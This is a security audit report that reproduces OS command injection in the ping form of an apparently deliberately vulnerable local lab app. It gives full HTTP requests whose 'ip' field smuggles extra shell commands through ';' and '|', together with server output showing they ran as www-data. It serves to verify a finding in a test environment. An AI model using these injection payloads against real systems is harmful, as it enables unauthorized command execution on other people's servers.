# H2 Independent Audit — Command Injection at `/vulnerabilities/exec/`

**Hypothesis:** The ping utility at `vulnerabilities/exec/` passes the `ip` parameter directly to a shell command without sanitization, enabling OS command injection.

**Auditor method:** Independent HTTP reproduction (no verifier evidence consulted).  
**Target:** `http://localhost:4280/vulnerabilities/exec/`  
**Auth:** `admin` / `password`, cookie `security=low`  
**Date:** 2026-08-02  
**Verdict:** **audited-confirmed**

---

## Setup (auditor-controlled)

1. Obtained fresh PHP session via `GET /login.php`, extracted CSRF `user_token`.
2. `POST /login.php` with `username=admin&password=password&Login=Login&user_token=...`
3. Set security level: `POST /security.php` with `security=low`.
4. Confirmed form: `POST` to `#`, field name `ip`, submit name `Submit`.

---

## Test 1 — Baseline (expected normal behavior)

**Request:**
```http
POST /vulnerabilities/exec/ HTTP/1.1
Host: localhost:4280
Content-Type: application/x-www-form-urlencoded
Cookie: PHPSESSID=<session>; security=low

ip=127.0.0.1&Submit=Submit
```

**Observed (excerpt of `<pre>` body):**
```
PING 127.0.0.1 (127.0.0.1): 56 data bytes
64 bytes from 127.0.0.1: icmp_seq=0 ttl=64 time=0.444 ms
...
4 packets transmitted, 4 packets received, 0% packet loss
```

Baseline shows only ping output for the supplied IP.

---

## Test 2 — Semicolon chain with auditor-unique marker

**Success criterion (chosen independently):** Response must contain the auditor-chosen marker string `AUDIT_CMD_H2_1785692841_XYZ99` *and* shell identity output from `id` / `uname -a` that a pure ping cannot produce.

**Request:**
```http
POST /vulnerabilities/exec/ HTTP/1.1
Host: localhost:4280
Content-Type: application/x-www-form-urlencoded
Cookie: PHPSESSID=<session>; security=low

ip=127.0.0.1%3B+echo+AUDIT_CMD_H2_1785692841_XYZ99%3B+id%3B+uname+-a&Submit=Submit
```

(Decoded body: `ip=127.0.0.1; echo AUDIT_CMD_H2_1785692841_XYZ99; id; uname -a&Submit=Submit`)

**Observed (full `<pre>` body):**
```
PING 127.0.0.1 (127.0.0.1): 56 data bytes
64 bytes from 127.0.0.1: icmp_seq=0 ttl=64 time=0.465 ms
64 bytes from 127.0.0.1: icmp_seq=1 ttl=64 time=0.096 ms
64 bytes from 127.0.0.1: icmp_seq=2 ttl=64 time=0.039 ms
64 bytes from 127.0.0.1: icmp_seq=3 ttl=64 time=0.055 ms
--- 127.0.0.1 ping statistics ---
4 packets transmitted, 4 packets received, 0% packet loss
round-trip min/avg/max/stddev = 0.039/0.164/0.465/0.175 ms
AUDIT_CMD_H2_1785692841_XYZ99
uid=33(www-data) gid=33(www-data) groups=33(www-data)
Linux 7e74ff468b27 6.12.76-linuxkit #1 SMP Tue Jul 21 14:38:37 UTC 2026 x86_64 GNU/Linux
```

**Result:** Marker reflected, `uid=33(www-data)` returned, kernel `uname` line returned. Commands after the semicolon executed as the web server user. **PASS.**

---

## Test 3 — Pipe operator (independent second technique)

**Success criterion:** Unique marker `PIPE_AUDIT_H2_79e364b8` must appear in the response body.

**Request body (decoded):**
```
ip=127.0.0.1 | echo PIPE_AUDIT_H2_79e364b8&Submit=Submit
```

**Observed (`<pre>` body):**
```
PIPE_AUDIT_H2_79e364b8
```

**Result:** Marker present; pipe injection also succeeds. **PASS.**

---

## Conclusion

The `ip` parameter is interpreted by a shell. Both `;` chaining and `|` piping execute arbitrary commands under `www-data`. The finding is **independently reproduced and confirmed**.

No ledger or verifier evidence files were read for this audit.
